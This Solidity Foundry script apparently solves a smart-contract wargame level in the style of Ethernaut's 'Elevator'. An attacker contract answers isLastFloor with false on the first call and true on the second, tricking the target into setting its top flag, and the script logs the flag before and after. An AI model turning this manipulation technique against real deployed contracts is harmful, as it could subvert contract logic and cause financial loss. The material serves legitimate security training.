// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    // Add interface methods here
    function goTo(uint256 _floor) external;
    function top() external view returns (bool);
}

contract MyElevator {
    bool private calledOnce;

    function isLastFloor(uint256) external returns (bool) {
        if (!calledOnce) {
            calledOnce = true;
            return false;
        }
        return true;
    }

    function attack(address _elevator, uint256 _floor) external {
        ITarget(_elevator).goTo(_floor);
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);
        
        console2.log("Top before attack:", target.top());

        MyElevator elevator = new MyElevator();
        elevator.attack(address(target), 1);
        
        console2.log("Top after attack:", target.top());

        tearDownBase();
    }
}
